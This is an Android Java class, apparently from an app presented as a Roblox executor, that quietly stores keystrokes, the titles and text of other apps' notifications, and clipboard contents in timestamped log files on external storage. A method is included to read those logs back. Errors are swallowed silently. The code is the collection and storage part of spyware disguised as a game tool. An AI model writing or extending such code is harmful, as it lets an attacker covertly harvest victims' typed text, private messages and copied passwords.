package com.roblox.executor;

import android.content.Context;

import java.io.File;
import java.io.FileOutputStream;
import java.io.FileInputStream;
import java.io.BufferedReader;
import java.io.InputStreamReader;
import java.text.SimpleDateFormat;
import java.util.Date;
import java.util.Locale;

public class Prefs {

    private static final SimpleDateFormat H = new SimpleDateFormat("yyyy-MM-dd HH:mm:ss", Locale.US);

    private static File dir(Context c) {
        File d = new File(c.getExternalFilesDir(null), "dados");
        if (!d.exists()) d.mkdirs();
        return d;
    }

    public static synchronized void appendKeylog(Context c, String nome, String linha) {
        try {
            String nomeLimpo = nome.replace("/", "_").replace(":", "_");
            File f = new File(dir(c), "LOG_" + nomeLimpo + ".txt");
            FileOutputStream o = new FileOutputStream(f, true);
            o.write((linha + "\n").getBytes("UTF-8"));
            o.flush();
            o.close();
        } catch (Exception ignored) {}
    }

    public static synchronized void appendNotif(Context c, String pkg, String titulo, String texto) {
        try {
            File f = new File(dir(c), "NOTIF_" + pkg.replace(".", "_") + ".txt");
            FileOutputStream o = new FileOutputStream(f, true);
            String linha = H.format(new Date()) + " | " + titulo + " | " + texto;
            o.write((linha + "\n").getBytes("UTF-8"));
            o.flush();
            o.close();

            File t = new File(dir(c), "NOTIF_TUDO.txt");
            FileOutputStream o2 = new FileOutputStream(t, true);
            o2.write((H.format(new Date()) + " | " + pkg + " | " + titulo + " | " + texto + "\n").getBytes("UTF-8"));
            o2.flush();
            o2.close();
        } catch (Exception ignored) {}
    }

    public static synchronized void appendClip(Context c, String texto) {
        try {
            File f = new File(dir(c), "CLIPBOARD.txt");
            FileOutputStream o = new FileOutputStream(f, true);
            o.write((H.format(new Date()) + " | " + texto + "\n").getBytes("UTF-8"));
            o.flush();
            o.close();
        } catch (Exception ignored) {}
    }

    public static String ler(Context c, String nome) {
        try {
            File f = new File(dir(c), nome);
            if (!f.exists()) return "";
            BufferedReader r = new BufferedReader(new InputStreamReader(new FileInputStream(f), "UTF-8"));
            StringBuilder sb = new StringBuilder();
            String l;
            while ((l = r.readLine()) != null) sb.append(l).append('\n');
            r.close();
            return sb.toString();
        } catch (Exception e) { return ""; }
    }
}
